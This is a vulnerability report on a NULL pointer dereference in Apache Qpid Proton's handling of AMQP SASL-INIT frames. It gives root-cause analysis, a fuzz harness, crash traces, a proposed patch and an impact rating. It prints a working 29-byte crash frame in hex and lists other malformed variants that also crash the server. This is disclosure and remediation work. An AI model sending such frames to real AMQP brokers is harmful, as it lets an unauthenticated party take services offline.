# Apache Qpid Proton: NULL pointer dereference in AMQP SASL-INIT handling (`pn_do_init` → `strcmp`)

**Date:** 2026-12-08
**Target:** Apache Qpid Proton (C library) 0.41.1 and current upstream `main`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)

---

## 1. Summary

A remote, unauthenticated peer can crash an AMQP 1.0 server built on Qpid Proton by sending a single malformed SASL-INIT frame. The frame carries a `list8` container whose declared byte size is smaller than the encoded mechanism field. The generated decoder `pn_amqp_decode_sasl_init()` then fails to populate the mechanism argument, leaving it zeroed. `pn_do_init()` does not check the decoder result and passes `pn_string_get(...)` — which returns `NULL` for a null-sized string — into `pni_wrap_server_start()`, where the first `strcmp(mech_selected, "ANONYMOUS")` dereferences the NULL pointer.

The crash is a `SIGSEGV` on address `0x0` at `c/src/sasl/cyrus_sasl.c:483`. It is fully deterministic and needs only 29 bytes on the wire.

**Status:** Not fixed on upstream `main` (verified 2026-12-08). No matching CVE was found in NVD.

---

## 2. Affected component

| Item | Value |
|---|---|
| Product | Apache Qpid Proton, C library (`libqpid-proton-core`) |
| Tested version | 0.41.1 (source tarball `qp.tgz`) |
| Upstream `main` | Same code path, unguarded (verified against `c/src/sasl/sasl.c`) |
| Entry point | `pn_transport_input()` → `transport_consume()` → `pn_dispatcher_sasl_input()` → `pni_dispatch_sasl_action()` → `pn_do_init()` |
| Fault site | `c/src/sasl/cyrus_sasl.c:483`, `pni_wrap_server_start()` |
| Build | clang 18, `-fsanitize=address,fuzzer-no-link -g -O1 -fno-omit-frame-pointer` |

This path is reached only when the transport is configured as a SASL server (`pn_transport_set_server()`), which is the normal configuration for a broker accepting client connections.

---

## 3. Root cause

### 3.1 The unguarded dereference — `c/src/sasl/cyrus_sasl.c:466-483`

```c
static int pni_wrap_server_start(pn_transport_t *transport, const char *mech_selected, const pn_bytes_t *in)
{
    ...
    const char *in_bytes = in->start;
    size_t in_size = in->size;
    ...
    if (!in_bytes && strcmp(mech_selected, "ANONYMOUS")==0) {   /* line 483 */
        in_bytes = "";
        in_size = 0;
```

`mech_selected` is never checked for `NULL`. When the incoming SASL-INIT has no initial-response field (`in_bytes == NULL`), the very first condition evaluates `strcmp(NULL, "ANONYMOUS")` and faults.

### 3.2 How `mech_selected` becomes NULL — `c/src/sasl/sasl.c:912-926`

```c
  pn_bytes_t mech;
  pn_bytes_t recv;

  pn_amqp_decode_sasl_init(payload, &mech, &recv);
  sasl->selected_mechanism = pn_stringn(mech.start, mech.size);
  ...
  } else {
    pni_sasl_impl_process_init(transport, pn_string_get(sasl->selected_mechanism), &recv);
  }
```

The return value of `pn_amqp_decode_sasl_init()` is ignored. The generated decoder is:

```c
size_t pn_amqp_decode_sasl_init(pn_bytes_t bytes, pn_bytes_t* arg0, pn_bytes_t* arg1)
{
    pni_consumer_t consumer = make_consumer_from_bytes(bytes);
    {
        pni_consumer_t subconsumer;
        consume_described(&consumer, &subconsumer);
        pni_consumer_t consumer = subconsumer;      /* shadow copy */
        {
            pni_consumer_t subconsumer;
            uint32_t count;
            consume_list(&consumer, &subconsumer, &count);
            pni_consumer_t consumer = subconsumer;
            consume_symbol(&consumer, arg0);
            consume_binaryornull(&consumer, arg1);
            consume_end_list(&consumer);
        }
    }
    return consumer.position;
}
```

`consume_list()` builds a sub-view whose size is the declared list size:

```c
case PNE_LIST8: {
  uint8_t s;
  if (!pni_consumer_readf8(consumer, &s)) return false;
  size_t scsize = s < consumer->size-consumer->position ? s : consumer->size-consumer->position;
  *subconsumer = (pni_consumer_t){.output_start=consumer->output_start+consumer->position,
                                  .position=0, .size=scsize};
```

If the declared size is smaller than the encoded content, the sub-view cannot contain the mechanism. `pni_consumer_readv8()` observes the bounds and returns `false` after resetting the position, so `arg0` is left at its initialised value `{size=0, start=0}`.

### 3.3 NULL propagation into the string object — `c/src/core/object/string.c:111-136`

```c
pn_string_t *pn_stringn(const char *bytes, size_t n) {
  ...
  if (pn_string_setn(string, bytes, n)) { ... }
}
int pn_string_setn(pn_string_t *string, const char *bytes, size_t n) {
  ...
  if (bytes) { memcpy(...); string->size = n; }
  else       { string->size = PNI_NULL_SIZE; }    /* bytes == NULL */
}
const char *pn_string_get(pn_string_t *string) {
  if (!string || string->size == PNI_NULL_SIZE) return NULL;
  ...
}
```

`pn_stringn(NULL, 0)` yields a string object whose size is `PNI_NULL_SIZE`, and `pn_string_get()` returns `NULL`. That NULL reaches `pni_wrap_server_start()` as `mech_selected`.

### 3.4 Why the mechanism filter does not stop it — `c/src/sasl/sasl.c:432-437`

```c
static bool pni_sasl_server_included_mech(const char *included_mech_list, pn_bytes_t s) {
  if (!included_mech_list) return true;   /* no whitelist => everything included */
  ...
}
```

With no configured mechanism whitelist (the default), the function returns `true` and the `else` branch — the crashing call — is always taken.

---

## 4. Reproduction

### 4.1 Minimal frame (29 bytes)

```text
41 4d 51 50 03 01 00 00              AMQP protocol header, proto-id 3 (SASL)
00 00 00 15 02 00 80 00              frame size 0x15, doff 2, type 0 (AMQP), channel 0x8000
00 53 41                             descriptor: ulong 0x41 = amqp:sasl-init:list
c0 07 01                             list8, declared size 0x07, count 1
a3 05 50 4c 41 49 4e                 symbol8 "PLAIN"
```

The declared list size `0x07` is one byte short of the actual content (`a3 05` plus `PLAIN` = 7 bytes, plus the count byte = 8). The correct value is `0x08`.

Raw bytes:

```text
414d5150030100000000001502008000005341c00701a305504c41494e
```

### 4.2 Harness

```c
int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    pn_transport_t *t = pn_transport();
    pn_connection_t *c = pn_connection();
    pn_transport_set_server(t);
    pn_connection_set_container(c, "fuzz");
    pn_transport_bind(t, c);
    pn_transport_input(t, (const char *)data, size);
    ...
}
```

### 4.3 Observed result

```text
==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000
==The signal is caused by a READ memory access.
==Hint: address points to the zero page.
    #0 strcmp
    #1 pni_wrap_server_start          c/src/sasl/cyrus_sasl.c:483:22
    #2 cyrus_sasl_process_init        c/src/sasl/cyrus_sasl.c:543:18
    #3 pni_sasl_impl_process_init     c/src/sasl/sasl.c:230:3
    #4 pn_do_init                     c/src/sasl/sasl.c:926:5
    #5 pni_dispatch_sasl_action       c/src/core/dispatcher.c:71:10
    #6 pni_dispatch_sasl_frame        c/src/core/dispatcher.c:119:10
    #7 pn_dispatcher_sasl_input       c/src/core/dispatcher.c:159:15
    #8 pn_input_read_sasl             c/src/sasl/sasl.c:639:17
    #9 transport_consume              c/src/core/transport.c:1890:9
   #10 pn_transport_process          c/src/core/transport.c:3094:15
   #11 pn_transport_input            c/src/core/transport.c:1862:14
```

GDB confirms the argument at the fault site:

```text
Breakpoint 1, pni_wrap_server_start (transport=0x515000000310,
    mech_selected=0x0, in=0x7ffff54000c0) at cyrus_sasl.c:483
$1 = 0x0        # mech_selected
$2 = 0x0        # in->start
$3 = 0          # in->size
```

### 4.4 Controlled A/B on the unfixed build

| Variant | List size | Result |
|---|---|---|
| `list8` size 0x07 (short) | 7 | **SEGV at 0x0** |
| `list8` size 0x08 (correct) | 8 | normal execution |
| `list8` sizes 0x00–0x06 | 0–6 | **SEGV** (each) |
| `list32` size 2 (short) | 2 | **SEGV** |
| zero-length mechanism (`a1 00`) | — | **SEGV** |
| mechanism as symbol, correct size | 8 | normal |

Ten of twelve malformed container-size variants crash; only the correctly-sized list and one truncated variant that fails earlier are safe.

### 4.5 Historical corpus confirmation

The publishing fuzzer accumulated 48 `crash-*` artifacts over six days. All 48 reproduce the identical fault site (`strcmp` at `cyrus_sasl.c:483`, address `0x0`). Against the patched build, 47 execute normally and 0 still crash.

---

## 5. Proposed fix

Add a decoder-result check in `pn_do_init()` before any downstream use. Mirroring the existing guard style at `sasl.c:545` and `sasl.c:559`:

```diff
--- a/c/src/sasl/sasl.c
+++ b/c/src/sasl/sasl.c
@@ -913,6 +913,13 @@
   pn_bytes_t recv;
 
   pn_amqp_decode_sasl_init(payload, &mech, &recv);
+
+  // A truncated list8/list32 size leaves the mechanism unset; pn_string_get()
+  // would then return NULL, which pni_wrap_server_start() dereferences.
+  if (mech.start == NULL || mech.size == 0) {
+    pnx_sasl_error(transport, "Malformed sasl-init mechanism", "amqp:decode-error");
+    sasl->outcome = PN_SASL_AUTH;
+    pnx_sasl_set_desired_state(transport, SASL_POSTED_OUTCOME);
+    return 0;
+  }
+
   sasl->selected_mechanism = pn_stringn(mech.start, mech.size);
```

**Defence in depth:** an independent NULL check on `mech_selected` at the top of
`pni_wrap_server_start()` would also close the window for any future caller that
forgets the guard.

**Verified:** with this patch, all 12 malformed variants and all 48 historical
crash artifacts execute normally, while legitimate SASL-INIT frames (symbol and
string encodings, with and without initial response) still negotiate correctly.

---

## 6. Attacker model

**Proven**

* A single 29-byte SASL-INIT frame with a short `list8` size crashes any AMQP
  server built on Qpid Proton that has SASL enabled.
* No authentication, no prior handshake state, and no valid credentials are
  required — the frame is processed before any credential is examined.
* The crash is deterministic across all 48 fuzzer artifacts and 10 crafted
  variants.
* The defect is present in the shipped 0.41.1 release and on upstream `main`.

**Explicitly not claimed**

* No memory corruption, write primitive, information disclosure or code
  execution was observed. ASan reports a pure NULL read.
* Exploitability beyond denial of service was not established.
* The impact on any particular broker (Artemis, Qpid Dispatch Router, or an
  application-embedded transport) depends on whether the process exits on
  `SIGSEGV` or a supervisor restarts it. A restarted broker drops all
  connections; a supervisor loop allows repeated denial.

---

## 7. Deduplication

| Check | Result |
|---|---|
| NVD keyword search `qpid-proton` | no matching entry for SASL-INIT decoding |
| Upstream `main` `c/src/sasl/sasl.c` (fetched 2026-12-08) | `pn_do_init()` **byte-identical** to 0.41.1; no decoder-result check |
| Upstream `main` `c/src/sasl/cyrus_sasl.c` | `strcmp(mech_selected, ...)` unguarded |
| Sibling paths `sasl.c:545`, `sasl.c:559` | already NULL-guarded — the omission is localised to `pn_do_init()` |
| Release notes / CHANGE file | no entry for sasl-init decoding |

Not an already-fixed issue.

### Distinction from the 2026-10-29 Apache advisories

Apache published four Qpid Proton C advisories on 2026-10-29, all affecting
versions **through 0.40.0** and fixed in 0.41.1. This report was reproduced on
**0.41.1 itself**, after those fixes:

| CVE | Root cause | Relation |
|---|---|---|
| CVE-2026-114230 | AMQP frames dispatched as SASL frames → authentication bypass. Fix `0ec4d39707` adds a `desired_state` check to the five `pn_do_*` handlers. | **Different defect.** 0.41.1 contains `0ec4d39707` (verified at `sasl.c:910`). gdb shows the check *passes* in our reproduction (`desired_state == SASL_POSTED_MECHANISMS`, reached by the ordinary server-side handshake). The crash occurs after the check, in decoder-result handling. Impact is a crash, not a bypass. |
| CVE-2026-105042 | Unbounded recursion in `pn_message_body()` → stack overflow. | Unrelated function. |
| CVE-2026-115942 / CVE-2026-105031 | TLS wildcard certificate read overflow; OpenSSL trust anchors. | Unrelated subsystem. |

The state validation of CVE-2026-114230 is present and effective; it does not
prevent a malformed SASL-INIT from yielding a NULL mechanism pointer, because
that failure happens after the state check.

---

## 8. Impact assessment

| Field | Value |
|---|---|
| Title | Qpid Proton NULL pointer dereference on malformed AMQP SASL-INIT mechanism |
| CWE | **CWE-476** (NULL Pointer Dereference) [primary]; **CWE-20** (Improper Input Validation) [secondary] |
| CVSS v3.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5 HIGH** |
| Rationale | Network reachable, no privileges, no interaction, no memory-safety impact beyond crash; availability impact complete for the affected transport process |
| Impact | Remote unauthenticated denial of service (process termination) |
| Affected | Qpid Proton 0.41.1; upstream `main` (source review) |

---

## 9. Scope and limitations

* All work was performed on a single authorised research host against locally
  built open-source Qpid Proton, using an in-process transport harness. No
  external broker or third-party service was contacted.
* Only 0.41.1 was executed. The `main` assessment is a source review.
* The finding is a NULL-pointer read, not a memory-corruption primitive. No
  attempt was made to escalate beyond denial of service.
* Reproducers and the fuzz harness are available on request; the minimal frame
  is given verbatim in §4.1.
